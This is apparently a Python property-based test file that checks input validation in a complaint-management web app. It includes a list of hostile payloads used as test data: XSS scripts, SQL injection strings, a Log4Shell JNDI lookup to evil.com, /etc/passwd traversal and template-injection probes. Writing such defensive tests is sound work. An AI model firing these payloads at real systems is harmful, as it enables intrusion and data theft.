#!/usr/bin/env python3
"""
Property-Based Tests for Input Validation
Feature: smart-complaint-management-system
Property 6: Input Validation Consistency
Validates: Requirements 3.5, 8.1, 8.2
"""

import pytest
import json
import tempfile
import os
from hypothesis import given, strategies as st, settings, assume
from app import create_app
from database import db
from models.user import User

# Test configuration
@pytest.fixture(scope='function')
def app():
    """Create test app with temporary database"""
    db_fd, db_path = tempfile.mkstemp()
    
    app = create_app()
    app.config['TESTING'] = True
    app.config['SQLALCHEMY_DATABASE_URI'] = f'sqlite:///{db_path}'
    app.config['WTF_CSRF_ENABLED'] = False
    app.config['JWT_SECRET_KEY'] = 'test-jwt-secret-key'
    
    with app.app_context():
        db.create_all()
        yield app
        db.drop_all()
    
    os.close(db_fd)
    os.unlink(db_path)

@pytest.fixture
def client(app):
    """Create test client"""
    return app.test_client()

@pytest.fixture
def auth_user(app, client):
    """Create authenticated user and return token"""
    with app.app_context():
        user = User(name="Test User", email="test@example.com", role='user')
        user.set_password("testpassword123")
        db.session.add(user)
        db.session.commit()
        
        login_response = client.post('/api/auth/login',
                                   data=json.dumps({'email': 'test@example.com', 'password': 'testpassword123'}),
                                   content_type='application/json')
        token = json.loads(login_response.data)['token']
        return token

# Hypothesis strategies for invalid inputs
invalid_strings = st.one_of(
    st.just(''),  # Empty string
    st.just(' '),  # Whitespace only
    st.just('\n'),  # Newline only
    st.just('\t'),  # Tab only
    st.text(max_size=0),  # Empty
    st.text().filter(lambda x: not x.strip()),  # Whitespace only
)

malicious_inputs = st.sampled_from([
    '<script>alert("xss")</script>',
    "'; DROP TABLE users; --",
    '"><script>alert(1)</script>',
    "' OR '1'='1",
    '<img src=x onerror=alert(1)>',
    '${jndi:ldap://evil.com/a}',
    '../../../etc/passwd',
    '{{7*7}}',
    '<%=7*7%>',
    '#{7*7}',
])

oversized_strings = st.text(min_size=1000, max_size=5000)

class TestInputValidationConsistency:
    """Property 6: Input Validation Consistency
    
    For any user input across all forms and API endpoints, 
    the system should validate data on both client and server sides, 
    rejecting invalid inputs with descriptive error messages.
    """
    
    @given(invalid_input=invalid_strings)
    @settings(max_examples=20, deadline=5000)
    def test_empty_input_validation_property(self, client, invalid_input):
        """Feature: smart-complaint-management-system, Property 6: Input Validation Consistency"""
        # Test registration with empty/invalid inputs
        register_data = {
            'name': invalid_input,
            'email': 'test@example.com',
            'password': 'validpassword123',
            'role': 'user'
        }
        
        response = client.post('/api/auth/register',
                             data=json.dumps(register_data),
                             content_type='application/json')
        
        # Property: Empty/whitespace inputs should be rejected
        assert response.status_code == 400
        response_data = json.loads(response.data)
        assert response_data['success'] is False
        assert 'error' in response_data
    
    @given(malicious_input=malicious_inputs)
    @settings(max_examples=15, deadline=5000)
    def test_malicious_input_validation_property(self, client, auth_user, malicious_input):
        """Test that malicious inputs are properly sanitized and rejected"""
        headers = {'Authorization': f'Bearer {auth_user}'}
        
        # Test complaint creation with malicious input
        complaint_data = {
            'title': malicious_input,
            'description': 'Valid description',
            'category': 'technical',
            'priority': 'medium'
        }
        
        response = client.post('/api/complaints',
                             data=json.dumps(complaint_data),
                             content_type='application/json',
                             headers=headers)
        
        # Property: System should either reject malicious input or sanitize it
        if response.status_code == 201:
            # If accepted, verify it's been sanitized
            complaint = json.loads(response.data)['complaint']
            # Should not contain script tags or SQL injection attempts
            assert '<script>' not in complaint['title'].lower()
            assert 'drop table' not in complaint['title'].lower()
        else:
            # If rejected, should return proper error
            assert response.status_code == 400
            response_data = json.loads(response.data)
            assert response_data['success'] is False
    
    @given(oversized_input=oversized_strings)
    @settings(max_examples=10, deadline=5000)
    def test_oversized_input_validation_property(self, client, auth_user, oversized_input):
        """Test that oversized inputs are properly rejected"""
        headers = {'Authorization': f'Bearer {auth_user}'}
        
        # Test with oversized title
        complaint_data = {
            'title': oversized_input,
            'description': 'Valid description',
            'category': 'technical',
            'priority': 'medium'
        }
        
        response = client.post('/api/complaints',
                             data=json.dumps(complaint_data),
                             content_type='application/json',
                             headers=headers)
        
        # Property: Oversized inputs should be rejected
        assert response.status_code == 400
        response_data = json.loads(response.data)
        assert response_data['success'] is False
    
    @given(
        invalid_email=st.one_of(
            st.just('notanemail'),
            st.just('@example.com'),
            st.just('user@'),
            st.just('user..user@example.com'),
            st.just('user@.com'),
            invalid_strings
        )
    )
    @settings(max_examples=20, deadline=5000)
    def test_email_validation_consistency(self, client, invalid_email):
        """Test email validation consistency across endpoints"""
        register_data = {
            'name': 'Valid Name',
            'email': invalid_email,
            'password': 'validpassword123',
            'role': 'user'
        }
        
        response = client.post('/api/auth/register',
                             data=json.dumps(register_data),
                             content_type='application/json')
        
        # Property: Invalid emails should be consistently rejected
        assert response.status_code == 400
        response_data = json.loads(response.data)
        assert response_data['success'] is False
        assert 'email' in response_data['error']['message'].lower()
    
    @given(
        invalid_category=st.text().filter(lambda x: x not in ['technical', 'billing', 'service', 'other'])
    )
    @settings(max_examples=15, deadline=5000)
    def test_enum_validation_consistency(self, client, auth_user, invalid_category):
        """Test that enum fields are properly validated"""
        headers = {'Authorization': f'Bearer {auth_user}'}
        
        complaint_data = {
            'title': 'Valid Title',
            'description': 'Valid description',
            'category': invalid_category,
            'priority': 'medium'
        }
        
        response = client.post('/api/complaints',
                             data=json.dumps(complaint_data),
                             content_type='application/json',
                             headers=headers)
        
        # Property: Invalid enum values should be rejected
        assert response.status_code == 400
        response_data = json.loads(response.data)
        assert response_data['success'] is False
    
    @given(
        missing_field=st.sampled_from(['title', 'description', 'category'])
    )
    @settings(max_examples=10, deadline=3000)
    def test_required_field_validation(self, client, auth_user, missing_field):
        """Test that missing required fields are properly validated"""
        headers = {'Authorization': f'Bearer {auth_user}'}
        
        complaint_data = {
            'title': 'Valid Title',
            'description': 'Valid description',
            'category': 'technical',
            'priority': 'medium'
        }
        
        # Remove the specified field
        del complaint_data[missing_field]
        
        response = client.post('/api/complaints',
                             data=json.dumps(complaint_data),
                             content_type='application/json',
                             headers=headers)
        
        # Property: Missing required fields should be rejected
        assert response.status_code == 400
        response_data = json.loads(response.data)
        assert response_data['success'] is False
        assert missing_field in response_data['error']['message'].lower()

if __name__ == '__main__':
    print("✅ Property-Based Tests for Input Validation")
    print("=" * 50)
    print("✅ Property 6: Input Validation Consistency")
    print("✅ Tests validate empty input rejection")
    print("✅ Tests validate malicious input sanitization")
    print("✅ Tests validate oversized input rejection")
    print("✅ Tests validate email format consistency")
    print("✅ Tests validate enum field validation")
    print("=" * 50)
    print("Run with: pytest backend/tests/test_property_input_validation.py -v")